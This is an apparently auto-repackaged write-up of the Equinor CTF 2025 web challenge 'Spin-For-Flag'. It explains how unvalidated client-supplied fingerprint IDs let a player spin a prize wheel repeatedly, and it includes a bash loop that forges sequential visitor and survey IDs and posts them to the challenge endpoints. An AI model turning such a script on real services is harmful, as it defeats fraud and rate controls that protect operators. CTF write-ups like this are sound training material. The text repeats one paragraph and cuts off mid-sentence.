# SIFI - Spin-For-Flag

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1930E39508B2E31E`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/web/Spin-For-Flag/sifi/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Spin-For-Flag/sifi/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

From the app/main.py file, it seems like there is an extensive amount of fingerprinting going on - but the fingerprinting is handled through the /api/fingerprint endpoint. This can be abused. The survey responses are also not stored in any way. It seems like it should be possible to send a POST request to the /api/fingerprint endpoint with a "random" survey_uuid, requestId and visitorId. If I then send a POST request to /api/spin with the same data, I should be able to spin the wheel. If this is done enough times, it should be possible to "win" the flag. Since the requestId is never handled or validated, I can also probably send in the same requestId in all my requests - which is always nice

## Concept

From the app/main.py file, it seems like there is an extensive amount of fingerprinting going on - but the fingerprinting is handled through the /api/fingerprint endpoint. This can be abused. The survey responses are also not stored in any way. It seems like it should be possible to send a POST request to the /api/fingerprint endpoint with a "random" survey_uuid, requestId and visitorId. If I then send a POST request to /api/spin with the same data, I should be able to spin the wheel. If this is done enough times, it should be possible to "win" the flag. Since the requestId is never handled or validated, I can also probably send in the same requestId in all my requests - which is always nice

## Objective

Reproduce the documented solution for SIFI - Spin-For-Flag and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

curl, file

## Phases

### exploitation: Exploitation

I created the following script to generate sequential survey_uuids and visitorIds, and send requests to first /api/fingerprint and then /api/spin: I manually watched out for parts of the flag, and pieced them together, to get the full flag: The looking for flag parts could of course have been done automatically, but I chose to do it manually to save time developing the bash script - I still had to watch it closely to see if there was some mistake I had made, and therefore I decided to do that pa

```bash
#!/usr/bin/bash

i=1000 # Constantly incrementing 4-digit ending of visitorId and survey_uuid
url="https://sifi-7eb3b191-spin4flag.ept.gg"

while(true); do # Because I have to watch for flags anyway, so I'll ^C manually

    # Build the payload
    payload="""{
        \"visitorId\":\"2025000000000000$i\",
        \"requestId\":\"0\",
        \"survey_uuid\":\"20250000-0000-0000-000000000000$i\",
        \"confidence\":{\"score\":0.995}
    }"""

    # Add the fingerprint
    curl -X POST "$url/api/fingerprint"\
        -H "Content-Type: application/json"\
        --data-raw "$payload"

    # Spin the wheel
    curl -s -X POST "$url/api/spin"\
        -H "Content-Type: application/json"\
        --data-raw "$payload" | jq . # Piping to jq makes it look prettier

    i=$((i + 1))
done
```

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/web/Spin-For-Flag/sifi/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Spin-For-Flag/sifi/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
